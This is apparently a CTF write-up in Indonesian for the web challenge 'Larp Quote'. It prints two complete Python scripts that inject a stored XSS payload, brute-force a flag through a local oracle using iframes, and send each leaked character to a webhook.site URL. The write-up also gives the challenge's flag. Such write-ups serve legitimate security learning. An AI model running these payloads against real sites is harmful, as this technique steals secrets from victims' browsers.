# Larp Quote (Web, 439 pts): CTF Final Schematics ITS 2026

| Field      | Value |
|------------|-------|
| 📅 Event      | CTF Final Schematics ITS 2026 |
| 🗂️ Category   | web |
| ⭐ Points     | 439 pts |
| 👥 Solves     | 4 |
| ✍️ Author     | rootkids |
| 👤 Solved by  | Blue Whale (lebih akuratnya saya Hard-Carry menggendong 2 rekan timku yang beban) |
| 📊 Status     | Solved |

## ⚡ TL;DR
Buat Python Solver Script sendiri untuk menyerang website-nya dengan teknik Cross-Site Scripting (XSS) Attack supaya mendapatkan flag-nya.

## 🎯 Challenge
![alt text]({AD6FCD4F-DED5-4FC6-9426-800636E151B4}.png)
- 📁 Files: `larpquote.zip` 
- 🌐 Service: `rCTF` 

## 👀 First look
![alt text]({60CDBDBF-495E-4947-9360-8E397DCED19A}.png)
![alt text]({4105BE64-3522-4920-B38A-1A9C3F5947A0}.png)

## 🛑 Dead ends
- Banyak hal yang tak terduga terjadi dalam menyelesaikan challenge ini misal DeepSeek saya habis tokennya atau Webhook.site requests nya habis karena saking seringnya dipakai.
- Menurut saya satu-satunya cara untuk solve challenge ini adalah hanya lewat Cross-Site Scripting (XSS) Attack.

## 💡 Solution
### Step 1:
Brainstorming ide untuk menyerang website tersebut http://103.152.242.90:21828/ . Setelah saya menganalisis dan chat ke DeepSeek. Akhirnya saya sepakat untuk menyerangnya lewat (XSS) Cross-Site Scripting Attack.

### Step 2: 
Buka Webhook.site lalu konfirmasi dulu apakah bisa dengan (XSS) Cross-Site Scripting Attack atau tidak (testing Kali Linux terminal). Dan setelah mengikuti perintahnya DeepSeek ternyata bisa weh.
![alt text]({7A3839F6-F6F3-4790-AF7E-116533786F3C}.png)

### Step 3:
Kemudian setelah banyak trial-and-error mencoba solving challenge ini mengikuti apa yang dikatakan oleh DeepSeek. 
![alt text]({17EFF007-60BC-4E73-950C-F467DFAEFC73}.png)
Akhirnya saya kepikiran membuat Python solver script sendiri untuk bisa solve challenge ini. Kemudian setelah banyak trial-and-error juga pada akhirnya saya dan DeepSeek berhasil membuat dua Solver Python Script yang paling berhasil kemudian pada akhirnya berhasil mendapatkan flag-nya. Selebihnya bisa kau baca di link-link DeepSeek yang tertera dibawah. Berikut ini adalah Python Solver Script nya :

```{python}
#!/usr/bin/env python3
"""
LARPQUOTE XSS brute-force exploit.

Exploits String.replace `$`` expansion in renderer.js to break out of the
JS string in get.html, then uses the /flag/legacy oracle to leak the flag
one character at a time via the puppeteer bot.

Prereq: pip install requests
"""

import requests
import time
import urllib.parse

# ============================ CONFIG ============================
TARGET        = "http://103.152.242.90:21828"
WEBHOOK_TOKEN = "bbb82d5d-b226-42fe-94df-1313c702c458"   # your webhook.site UUID
WEBHOOK_BASE  = f"https://webhook.site/{WEBHOOK_TOKEN}"
WEBHOOK_API   = f"https://webhook.site/token/{WEBHOOK_TOKEN}/requests"

# Start safely from "SCH26{" — if you are *sure* "M" is real you can use "SCH26{M"
FLAG_START = "SCH26{"

# Full alphabet (includes `}` so we stop automatically when we see it)
ALPHABET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-"

MAX_ROUNDS = 40
ROUND_WAIT = 12      # seconds to wait after triggering the bot
POLL_STEP  = 1.5
# =================================================================


def clear_quotes():
    try:
        requests.delete(f"{TARGET}/quote/clear", timeout=10)
    except requests.RequestException as e:
        print(f"  [!] clear_quotes: {e}")


def create_quote(author: str):
    try:
        r = requests.post(
            f"{TARGET}/quote",
            data={"author": author, "content": "x"},
            allow_redirects=False,
            timeout=15,
        )
    except requests.RequestException as e:
        print(f"  [!] create_quote: {e}")
        return None
    if r.status_code not in (301, 302, 303, 307, 308):
        print(f"  [!] create_quote HTTP {r.status_code}: {r.text[:150]}")
        return None
    loc = r.headers.get("Location", "")
    return loc.rsplit("/", 1)[-1] if loc else None


def trigger_bot(qid: str):
    try:
        r = requests.post(f"{TARGET}/report", data={"id": qid}, timeout=30)
        return r.status_code
    except requests.RequestException as e:
        print(f"  [!] trigger_bot: {e}")
        return None


def webhook_hits():
    """Return set of decoded exfil paths already received on webhook.site."""
    try:
        r = requests.get(WEBHOOK_API, timeout=15)
        data = r.json().get("data", [])
    except Exception as e:
        print(f"  [!] webhook poll: {e}")
        return set()
    hits = set()
    for entry in data:
        url = entry.get("url", "")
        if not url:
            continue
        seg = url.rsplit("/", 1)[-1]
        try:
            hits.add(urllib.parse.unquote(seg))
        except Exception:
            pass
    return hits


def build_payload(prefix: str) -> str:
    """
    Build the XSS payload. Leading `$`` exploits String.replace in
    renderer.js: it inserts 'const author = \'' before us, producing

        const author = 'const author = '; <our JS> // ';

    Our JS then chains iframes to brute-force the flag via the
    /flag/legacy oracle.
    """
    return (
        "$`;"
        "let p=`" + prefix + "`;"
        "let a=`" + ALPHABET + "`;"
        "let seen=new Set();"
        "window.onmessage=function(e){"
            "let d=e.data;"
            "if(typeof d!==`string`||d.indexOf(`HIT:`)!==0)return;"
            "let c=d.slice(4);"
            "let k=p.length+`:`+c;"
            "if(seen.has(k))return;"
            "seen.add(k);"
            "p+=c;"
            "new Image().src=`" + WEBHOOK_BASE + "/`+encodeURIComponent(p);"
            "if(c!==`}`)go();"
        "};"
        "function go(){"
            "for(let c of a){"
                "let f=document.createElement(`iframe`);"
                "document.body.appendChild(f);"
                "let w=f.contentWindow;"
                "w.JANGANLUPADAFTARARA=1;"
                "w.onerror=function(){try{parent.postMessage(`HIT:`+c,`*`)}catch(e){}};"
                "let b=w.document.body;"
                "if(!b){b=w.document.createElement(`body`);"
                    "w.document.documentElement.appendChild(b)}"
                "let s=w.document.createElement(`script`);"
                "s.src=`http://127.0.0.1:6969/flag/legacy?f=`+encodeURIComponent(p+c);"
                "b.appendChild(s)"
            "}"
        "}"
        "go();//"
    )


def main():
    print(f"[*] Target:  {TARGET}")
    print(f"[*] Webhook: {WEBHOOK_BASE}")
    print(f"[*] Start:   {FLAG_START!r}\n")

    prefix = FLAG_START
    round_no = 0

    while not prefix.endswith("}") and round_no < MAX_ROUNDS:
        round_no += 1
        print(f"===== ROUND {round_no} =====")
        print(f"[*] Prefix: {prefix!r}  (len={len(prefix)})")

        clear_quotes()
        time.sleep(0.5)

        payload = build_payload(prefix)
        qid = create_quote(payload)
        if not qid:
            print("  [!] Could not create quote, retrying...")
            time.sleep(2)
            continue
        print(f"[*] Quote id: {qid}")

        before = webhook_hits()
        print(f"[*] Webhook has {len(before)} prior hits")

        status = trigger_bot(qid)      # blocks ~10 s (bot timeout)
        print(f"[*] Bot returned: {status}")

        # Poll webhook for fresh hits (webhook.site can lag a bit)
        best = prefix
        deadline = time.time() + ROUND_WAIT
        while time.time() < deadline:
            time.sleep(POLL_STEP)
            new = webhook_hits() - before
            if new:
                cand = max(new, key=len)
                if len(cand) > len(best):
                    best = cand
                    print(f"  [+] Progress: {best!r}")
                    if best.endswith("}"):
                        break
                # once we've got at least one new char, keep polling a bit
                if len(best) > len(prefix):
                    deadline = max(deadline, time.time() + 4)

        if len(best) > len(prefix):
            prefix = best
            print(f"[+] Prefix extended -> {prefix!r}\n")
        else:
            print("[!] No progress this round — retrying.\n")

    print("=" * 52)
    print(f"[+] FINAL FLAG: {prefix}")
    print("=" * 52)


if __name__ == "__main__":
    main()
```
Dan juga ini
```{python}
#!/usr/bin/env python3
"""
Resume the LARPQUOTE XSS brute-force from a known prefix.
Usage:
    python3 exploit_continue.py "SCH26{M4k4NYa_jaN64n_Keb"
    python3 exploit_continue.py "SCH26{"            # verify from scratch
"""
import sys, time, urllib.parse, requests

TARGET         = "http://103.152.242.90:21828"
WEBHOOK_TOKEN  = "79b7cc9e-794b-409b-823f-20146c50f613"      # <-- NEW
WEBHOOK_BASE   = f"https://webhook.site/{WEBHOOK_TOKEN}"
WEBHOOK_API    = f"https://webhook.site/token/{WEBHOOK_TOKEN}/requests"

ALPHABET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-"

MAX_ROUNDS    = 60
ROUND_WAIT    = 15
STAGNATION    = 6

def clear_quotes():
    try: requests.delete(f"{TARGET}/quote/clear", timeout=10)
    except Exception: pass

def create_quote(author):
    try:
        r = requests.post(f"{TARGET}/quote",
                          data={"author": author, "content": "x"},
                          allow_redirects=False, timeout=15)
        if r.status_code in (301,302,303,307,308):
            return r.headers.get("Location", "").rsplit("/",1)[-1]
    except Exception: pass
    return None

def trigger_bot(qid):
    try:
        return requests.post(f"{TARGET}/report", data={"id": qid}, timeout=30).status_code
    except Exception:
        return None

def webhook_hits():
    try:
        data = requests.get(WEBHOOK_API, timeout=15).json().get("data", [])
    except Exception:
        return set()
    out = set()
    for e in data:
        seg = e.get("url", "").rsplit("/", 1)[-1]
        try: out.add(urllib.parse.unquote(seg))
        except Exception: pass
    return out

def build_payload(prefix):
    return (
        "$`;"
        f"let p=`{prefix}`;"
        f"let a=`{ALPHABET}`;"
        "let seen=new Set();"
        "window.onmessage=function(e){"
            "let d=e.data;"
            "if(typeof d!==`string`||d.indexOf(`HIT:`)!==0)return;"
            "let c=d.slice(4);"
            "let k=p.length+`:`+c;"
            "if(seen.has(k))return;"
            "seen.add(k);"
            "p+=c;"
            f"new Image().src=`{WEBHOOK_BASE}/`+encodeURIComponent(p);"
            "if(c!==`}`)go();"
        "};"
        "function go(){"
            "for(let c of a){"
                "let f=document.createElement(`iframe`);"
                "document.body.appendChild(f);"
                "let w=f.contentWindow;"
                "w.JANGANLUPADAFTARARA=1;"
                "w.onerror=function(){try{parent.postMessage(`HIT:`+c,`*`)}catch(e){}};"
                "let b=w.document.body;"
                "if(!b){b=w.document.createElement(`body`);"
                    "w.document.documentElement.appendChild(b)}"
                "let s=w.document.createElement(`script`);"
                "s.src=`http://127.0.0.1:6969/flag/legacy?f=`+encodeURIComponent(p+c);"
                "b.appendChild(s)"
            "}"
        "}"
        "go();//"
    )

def main():
    if len(sys.argv) < 2:
        print("usage: python3 exploit_continue.py 'SCH26{...'"); sys.exit(1)
    prefix = sys.argv[1]
    print(f"[*] Target  : {TARGET}")
    print(f"[*] Webhook : {WEBHOOK_BASE}")
    print(f"[*] Start   : {prefix!r}  (len={len(prefix)})\n")

    stagnation = 0
    for rnd in range(1, MAX_ROUNDS + 1):
        print(f"=== Round {rnd} | len={len(prefix)} ===")
        clear_quotes(); time.sleep(0.4)

        qid = create_quote(build_payload(prefix))
        if not qid:
            print("  [!] could not create quote"); stagnation += 1; time.sleep(2)
            continue
        print(f"  qid={qid}")

        before = webhook_hits()
        status = trigger_bot(qid)
        print(f"  bot -> {status}")

        best, deadline = prefix, time.time() + ROUND_WAIT
        while time.time() < deadline:
            time.sleep(1.5)
            cands = [h for h in (webhook_hits() - before)
                     if h.startswith(prefix) and len(h) > len(prefix)]
            if cands:
                longest = max(cands, key=len)
                if len(longest) > len(best):
                    best = longest
                    print(f"  [+] {best!r}")
                    deadline = max(deadline, time.time() + 3)
                if best.endswith("}"):
                    break

        if len(best) > len(prefix):
            prefix = best
            stagnation = 0
            if prefix.endswith("}"):
                print("\n[+] closing brace found — stopping")
                break
        else:
            stagnation += 1
            print(f"  [!] no progress (stagnation={stagnation}/{STAGNATION})")
            if stagnation >= STAGNATION:
                print("[!] stuck — the current prefix may contain a false positive")
                break

    print("\n" + "=" * 56)
    print(f"RESULT: {prefix}")
    print("=" * 56)

if __name__ == "__main__":
    main()
```

## 🚩 Flag
`SCH26{M4k4NYa_jaN64n_Keb4NY4KaN_14rpin6}` 
![alt text]({476B9C84-DC95-4F0A-87C5-A8B8703EDA73}.png)

## 🧠 Lessons learned
- Harus berpikir kreatif di luar nalar seperti meminjam-pinjam laptop timku untuk chat DeepSeek dan Webhook.site supaya bisa solve challenge ini dengan berhasil 100%.
- Dan juga jadi orang harus SABAR.

## 📚 References
- https://chat.deepseek.com/share/bs9lgfmt7asjlygfc5 
- https://chat.deepseek.com/share/fop1orxhiv1a7ojhdy
- https://chat.deepseek.com/share/e8d338tuhzzf83nld7
- https://chat.deepseek.com/share/f7i8evivnmbxwjobat
- You can check my Google Docs also = https://docs.google.com/document/d/1J-fA9TgHiG8RHEnpelyWxZR7UOzMER_ThDK2bonfn3c/edit?usp=sharing



